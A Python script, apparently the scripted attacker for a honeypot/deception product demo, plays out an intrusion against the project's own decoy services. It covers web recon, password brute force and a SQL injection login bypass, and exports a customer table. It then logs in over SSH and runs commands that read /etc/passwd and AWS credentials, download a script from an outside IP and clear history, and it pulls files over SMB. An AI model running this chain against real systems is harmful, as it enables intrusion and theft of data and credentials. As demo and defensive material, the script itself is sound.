"""Scripted attacker for the Off The Map demo. Runs the same story every time.

    docker compose --profile demo run --rm attacker            # waits for the defender to click Block
    docker compose --profile demo run --rm attacker --auto-block   # also clicks Block itself (CI / rehearsal)

From a second laptop:  TARGET=<defender-ip> python attack.py
"""
import argparse
import os
import re
import socket
import sys
import time
from pathlib import Path

import paramiko
import requests

T = os.environ.get("TARGET", "127.0.0.1")
WEB = f"http://{T}:{os.environ.get('WEB_PORT', '8080')}"
APP = f"http://{T}:{os.environ.get('APP_PORT', '8088')}"
SSH_PORT = int(os.environ.get("SSH_PORT", 2222))
ENGINE = os.environ.get("ENGINE", f"http://{T}:8000")
_DASH_TOKEN = os.environ.get("OTM_DASHBOARD_TOKEN", "")
API_HEADERS = {"Authorization": f"Bearer {_DASH_TOKEN}"} if _DASH_TOKEN else {}  # only needed when the dashboard token is set
LOOT = Path(os.environ.get("LOOT", "loot"))

C = {"r": "\033[31m", "g": "\033[32m", "y": "\033[33m", "c": "\033[36m", "d": "\033[2m", "b": "\033[1m", "x": "\033[0m"}


def say(msg, col="c"):
    print(f"{C[col]}{msg}{C['x']}", flush=True)


def pause(s):
    time.sleep(s * SPEED)


def typed(cmd):
    sys.stdout.write(f"{C['g']}$ {C['x']}")
    for ch in cmd:
        sys.stdout.write(ch)
        sys.stdout.flush()
        time.sleep(0.045 * SPEED)
    print()


def probe_app(tag=""):
    try:
        r = requests.get(APP + "/", timeout=3)
        say(f"  real app {APP}  ->  HTTP {r.status_code}  {tag}", "g")
        return True
    except requests.exceptions.ConnectionError as e:
        reason = "connection refused" if "refused" in str(e).lower() or "reset" in str(e).lower() else type(e).__name__
        say(f"  real app {APP}  ->  {reason.upper()}  {tag}", "r")
        return False
    except requests.exceptions.RequestException as e:
        say(f"  real app {APP}  ->  {type(e).__name__}  {tag}", "r")
        return False


def phase_recon(s):
    say("\n[1] Recon: what is exposed?", "b")
    probe_app("(baseline: production is reachable)")
    for path in ["/", "/robots.txt", "/.env", "/admin", "/backup/", "/phpmyadmin", "/wp-login.php", "/.git/config"]:
        r = s.get(WEB + path, allow_redirects=False, timeout=5)
        say(f"  GET {path:<16} {r.status_code}", "d")
        if path == "/.env" and r.ok:
            say("  .env leaks DB + AWS secrets: " + " ".join(ln for ln in r.text.splitlines() if ln.startswith(("DB_USERNAME", "AWS_ACCESS"))), "y")
        pause(0.3)


def phase_login(s):
    say("\n[2] Brute force the admin console, then SQL injection", "b")
    for u, p in [("admin", "123456"), ("admin", "password1"), ("root", "root"), ("admin", "acme2024")]:
        r = s.post(WEB + "/login", data={"username": u, "password": p}, allow_redirects=False, timeout=5)
        say(f"  {u}:{p:<12} -> {r.status_code}", "d")
        pause(0.4)
    r = s.post(WEB + "/login", data={"username": "admin' OR 1=1-- ", "password": "x"}, allow_redirects=False, timeout=5)
    say(f"  admin' OR 1=1--   -> {r.status_code} {r.headers.get('location', '')}  (we're in!)", "y")
    pause(0.8)


def phase_loot(s):
    say("\n[3] Browse the database, read deployment settings, export the customers table", "b")
    s.get(WEB + "/admin", timeout=5)
    r = s.get(WEB + "/admin/settings", timeout=5)
    m = re.search(r"User (\w+)\s+# password: ([^\s<]+)", r.text)
    creds = (m.group(1), m.group(2)) if m else ("deploy", "D3ploy!2024")
    say(f"  leaked SSH creds: {creds[0]} / {creds[1]}", "y")
    pause(0.5)
    s.get(WEB + "/db", timeout=5)
    s.get(WEB + "/db/table/customers", timeout=5)
    s.post(WEB + "/db/query", data={"q": "SELECT name, email, card_last4 FROM customers WHERE plan='Enterprise'"}, timeout=5)
    pause(0.5)
    r = s.get(WEB + "/db/export", params={"table": "customers"}, timeout=10)
    LOOT.mkdir(exist_ok=True)
    out = LOOT / "customers_backup.sql"
    out.write_text(r.text)
    say(f"  downloaded {out} ({len(r.text)} bytes)", "y")
    return creds


def phase_ssh(creds):
    say("\n[4] SSH into the database server with the leaked password", "b")
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(T, SSH_PORT, creds[0], creds[1], look_for_keys=False, allow_agent=False, timeout=10)
    ch = c.invoke_shell(width=120, height=32)
    pause(1.0)
    ch.recv(65535)

    def run(cmd, wait=0.9):
        typed(cmd)
        ch.send(cmd + "\n")
        pause(wait)
        # wait for the next prompt: commands Gemini improvises can take several seconds
        buf = b""
        deadline = time.time() + 25
        while time.time() < deadline:
            while ch.recv_ready():
                buf += ch.recv(65535)
            if buf.rstrip().endswith((b"$", b"#")) and b"\n" in buf:
                break
            time.sleep(0.1)
        text = buf.decode(errors="replace").replace("\r", "")
        lines = text.split("\n")[1:-1]  # drop the echoed command and the next prompt
        for ln in lines[:14]:
            print("  " + ln)
        if len(lines) > 14:
            print(f"  ... ({len(lines) - 14} more lines)")
        seen[cmd] = "\n".join(lines)

    seen = {}

    for cmd in ["whoami", "id", "uname -a", "lsblk", "dpkg -l | grep -i mysql", "cat /etc/passwd", "ls -la", "cat notes.txt",
                "grep -ri aws .", "ls -la", "cat .aws/credentials", "sudo -l", "wget http://203.0.113.66/x.sh",
                "history -c", "exit"]:
        if cmd == "sudo -l":
            typed(cmd)
            ch.send(cmd + "\n")
            pause(0.6)
            ch.send("hunter2\n")
            time.sleep(2.0)
            buf = b""
            while ch.recv_ready():
                buf += ch.recv(65535)
            print("  " + buf.decode(errors="replace").replace("\r", "").strip().split("\n")[-2])
            continue
        run(cmd)
    c.close()
    return seen.get("cat .aws/credentials", "")


def phase_aws(creds_text: str):
    """Use the stolen AWS keys 'from home': an S3 ListBuckets call signed with the planted key."""
    say("\n[5b] Later, the stolen AWS keys are tried against the cloud", "b")
    m = re.search(r"aws_access_key_id = (AKIA\w{16})", creds_text)
    ep = re.search(r"endpoint_url = (\S+)", creds_text)
    if not m:
        say("  (no AWS keys captured)", "d")
        return
    url = ENGINE + "/aws/"  # endpoint_url in the stolen file; the demo container reaches it via the engine name
    stamp = time.strftime("%Y%m%d")
    auth = (f"AWS4-HMAC-SHA256 Credential={m.group(1)}/{stamp}/ap-south-1/s3/aws4_request, "
            "SignedHeaders=host;x-amz-content-sha256;x-amz-date, Signature=" + "0" * 64)
    try:
        r = requests.get(url, headers={"Authorization": auth, "x-amz-date": time.strftime("%Y%m%dT%H%M%SZ"),
                                       "x-amz-content-sha256": "UNSIGNED-PAYLOAD",
                                       "User-Agent": "aws-cli/2.17.0 Python/3.12.6 Linux/6.8.0 exe/x86_64.kali"}, timeout=5)
        say(f"  aws s3 ls --profile default  (endpoint {ep.group(1) if ep else 'aws'})  ->  HTTP {r.status_code} AccessDenied", "y")
    except requests.exceptions.RequestException as e:
        say(f"  aws call failed: {type(e).__name__}", "r")
    pause(0.8)


def phase_smb(creds):
    say("\n[4c] The finance file server: list shares, grab files (SMB)", "b")
    try:
        from impacket.smbconnection import SMBConnection
        port = int(os.environ.get("SMB_PORT", 445))
        conn = SMBConnection(T, T, sess_port=port, timeout=10)
        conn.login(creds[0], creds[1], domain="CORP")
        shares = [s["shi1_netname"][:-1] for s in conn.listShares()]
        say("  shares: " + ", ".join(shares), "d")
        for share in ("FINANCE", "BACKUPS"):
            names = [f.get_longname() for f in conn.listPath(share, "*") if f.get_longname() not in (".", "..")]
            say(f"  \\\\{share}: " + ", ".join(names), "d")
            pause(0.4)
        LOOT.mkdir(exist_ok=True)
        for share, name in (("BACKUPS", "acme_prod_2024-12-03.sql"), ("FINANCE", "Vendor_Bank_Details.txt")):
            with open(LOOT / name, "wb") as f:
                conn.getFile(share, name, f.write)
            say(f"  downloaded \\\\{share}\\{name} ({(LOOT / name).stat().st_size} bytes)", "y")
        conn.logoff()
    except Exception as e:
        say(f"  SMB failed: {type(e).__name__}: {e}", "r")
    pause(0.8)


def phase_payroll():
    say("\n[4b] Try the payroll admin from notes.txt on the real app", "b")
    try:
        r = requests.post(APP + "/login", data={"username": "svc_payroll_admin", "password": "Payr0ll!Adm1n"},
                          allow_redirects=False, timeout=5)
        say(f"  svc_payroll_admin -> HTTP {r.status_code} (it never works: it's a honeytoken)", "y")
    except requests.exceptions.RequestException as e:
        say(f"  payroll login failed: {type(e).__name__}", "r")
    pause(0.8)


def phase_open_bait():
    say("\n[5] Later, the stolen dump is opened on another machine (import replays its replication host)", "b")
    from open_bait import open_bait
    open_bait(str(LOOT / "customers_backup.sql"))


def my_ip() -> str:
    s = socket.create_connection((T, SSH_PORT), timeout=5)
    ip = s.getsockname()[0]
    s.close()
    return ip


def phase_return(s, creds):
    say(f"\n[R] Same attacker, new address ({my_ip()}): straight back to the loot", "b")
    for path in ["/robots.txt", "/.env", "/admin"]:
        r = s.get(WEB + path, allow_redirects=False, timeout=5)
        say(f"  GET {path:<16} {r.status_code}", "d")
        pause(0.3)
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(T, SSH_PORT, creds[0], creds[1], look_for_keys=False, allow_agent=False, timeout=10)
    for cmd in ["whoami", "cat .aws/credentials", "ls -la backups"]:
        typed(cmd)
        _, out, _ = c.exec_command(cmd, timeout=25)
        for ln in out.read().decode(errors="replace").splitlines()[:6]:
            print("  " + ln)
        pause(0.6)
    c.close()


def phase_wait_block(auto: bool):
    say("\n[6] Attacker keeps poking the real app. Defender: click BLOCK on the dashboard.", "b")
    if auto:
        pause(2)
        sessions = requests.get(ENGINE + "/api/sessions", headers=API_HEADERS, timeout=5).json()
        ip = my_ip()
        me = next((s for s in sessions if s["src_ip"] == ip), None) or next(s for s in sessions if "ssh" in s["decoys"])
        r = requests.post(f"{ENGINE}/api/sessions/{me['id']}/block", headers=API_HEADERS, timeout=5)
        say(f"  (auto-block) defender clicked Block on {me['id']} ({me['src_ip']}): HTTP {r.status_code}", "y")
    t0 = time.time()
    while time.time() - t0 < 180:
        if not probe_app():
            say("\nBlocked. The trap held, the data was fake, and the real app is now closed to this attacker.", "r")
            for _ in range(2):
                pause(1.5)
                probe_app("(retry)")
            return
        pause(2)
    say("\nNo block within 3 minutes; stopping.", "y")


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--auto-block", action="store_true", help="also click Block via the API")
    ap.add_argument("--fast", action="store_true", help="no dramatic pauses")
    ap.add_argument("--skip-bait", action="store_true")
    ap.add_argument("--returning", action="store_true", help="short run: the same attacker back from a new IP")
    args = ap.parse_args()
    SPEED = 0.2 if args.fast else 1.0
    for _ in range(30):
        try:
            socket.create_connection((T, SSH_PORT), timeout=2).close()
            break
        except OSError:
            say("waiting for target...", "d")
            time.sleep(2)
    s = requests.Session()
    s.headers["User-Agent"] = "Mozilla/5.0 (X11; Kali Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0"
    if args.returning:
        phase_return(s, ("deploy", "D3ploy!2024"))
        phase_wait_block(args.auto_block)
        sys.exit(0)
    phase_recon(s)
    phase_login(s)
    creds = phase_loot(s)
    aws_text = phase_ssh(creds)
    phase_smb(creds)
    phase_payroll()
    if not args.skip_bait:
        phase_open_bait()
        phase_aws(aws_text)
    phase_wait_block(args.auto_block)
